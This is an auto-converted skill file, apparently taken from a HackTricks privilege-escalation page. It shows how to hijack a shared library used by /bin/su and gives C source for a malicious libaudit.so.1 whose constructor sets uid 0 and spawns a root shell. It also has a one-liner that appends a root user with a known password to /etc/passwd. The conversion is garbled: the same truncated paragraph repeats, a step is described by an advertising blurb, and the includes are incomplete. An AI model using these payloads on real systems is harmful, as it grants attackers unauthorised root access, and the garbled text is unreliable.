---
id: challenge-payloads-to-execute-209653
name: Payloads to execute
description: Add user with password to _/etc/passwd_ Change password inside _/etc/shadow_ Add user to sudoers in _/etc/sudoers_ Abuse docker through the docker socket, usually in _/run/docker.sock_ or _/var/run/docker.sock_
category: misc
triggers: [payloads to execute, general, unknown, payloads, execute]
tools: [objdump, file, openssl, docker]
artifacts: [.so]
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: shishirsub10-hacktricks-6b97af8d7741
source_type: challenge
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Payloads to execute

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-6b97af8d7741.json` (`TECH-5E5147BB36F8D6B4`)
**Source validation:** `imported`

## When to use

- Payloads to execute
- general
- Unknown

## Steps

### 1. Overwriting a library

Check a library used by some binary, in this case /bin/su: In this case lets try to impersonate /lib/x86_64-linux-gnu/libaudit.so.1.\ So, check for functions of this library used by the su binary: The symbols audit_open, audit_log_acct_message, audit_log_acct_message and audit_fd are probably from the libaudit.so.1 library. As the libaudit.so.1 will be overwritten by the malicious shared library, these symbols should be present in the new shared library, otherwise the program will not be able to

```bash
ldd /bin/su
        linux-vdso.so.1 (0x00007ffef06e9000)
        libpam.so.0 => /lib/x86_64-linux-gnu/libpam.so.0 (0x00007fe473676000)
        libpam_misc.so.0 => /lib/x86_64-linux-gnu/libpam_misc.so.0 (0x00007fe473472000)
        libaudit.so.1 => /lib/x86_64-linux-gnu/libaudit.so.1 (0x00007fe473249000)
        libc.so.6 => /lib/x86_64-linux-gnu/libc.so.6 (0x00007fe472e58000)
        libdl.so.2 => /lib/x86_64-linux-gnu/libdl.so.2 (0x00007fe472c54000)
        libcap-ng.so.0 => /lib/x86_64-linux-gnu/libcap-ng.so.0 (0x00007fe472a4f000)
        /lib64/ld-linux-x86-64.so.2 (0x00007fe473a93000)
```

### 2. Overwriting a library (command 2)

Check a library used by some binary, in this case /bin/su: In this case lets try to impersonate /lib/x86_64-linux-gnu/libaudit.so.1.\ So, check for functions of this library used by the su binary: The symbols audit_open, audit_log_acct_message, audit_log_acct_message and audit_fd are probably from the libaudit.so.1 library. As the libaudit.so.1 will be overwritten by the malicious shared library, these symbols should be present in the new shared library, otherwise the program will not be able to

```bash
objdump -T /bin/su | grep audit
0000000000000000      DF *UND*  0000000000000000              audit_open
0000000000000000      DF *UND*  0000000000000000              audit_log_user_message
0000000000000000      DF *UND*  0000000000000000              audit_log_acct_message
000000000020e968 g    DO .bss   0000000000000004  Base        audit_fd
```

### 3. Overwriting a library (command 3)

Check a library used by some binary, in this case /bin/su: In this case lets try to impersonate /lib/x86_64-linux-gnu/libaudit.so.1.\ So, check for functions of this library used by the su binary: The symbols audit_open, audit_log_acct_message, audit_log_acct_message and audit_fd are probably from the libaudit.so.1 library. As the libaudit.so.1 will be overwritten by the malicious shared library, these symbols should be present in the new shared library, otherwise the program will not be able to

```bash
#include
#include
#include

//gcc -shared -o /lib/x86_64-linux-gnu/libaudit.so.1 -fPIC inject.c

int audit_open;
int audit_log_acct_message;
int audit_log_user_message;
int audit_fd;

void inject()__attribute__((constructor));

void inject()
{
    setuid(0);
    setgid(0);
    system("/bin/bash");
}
```

### 4. Add new root user to /etc/passwd

Learn AWS hacking from zero to hero with htARTE (HackTricks AWS Red Team Expert)! Do you work in a cybersecurity company? Do you want to see your company advertised in HackTricks? or do you want to have access to the latest version of the PEASS or download HackTricks in PDF? Check the SUBSCRIPTION PLANS! Discover The PEASS Family, our collection of exclusive NFTs Get the official PEASS & HackTricks swag Join the 💬 Discord group or the telegram group or follow me on Twitter 🐦@carlospolopm. Share

```bash
echo hacker:$((mkpasswd -m SHA-512 myhackerpass || openssl passwd -1 -salt mysalt myhackerpass || echo '$1$mysalt$7DTZJIc9s6z60L6aj0Sui.') 2>/dev/null):0:0::/:/bin/bash >> /etc/passwd
```

## Placeholders to review

`UND`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
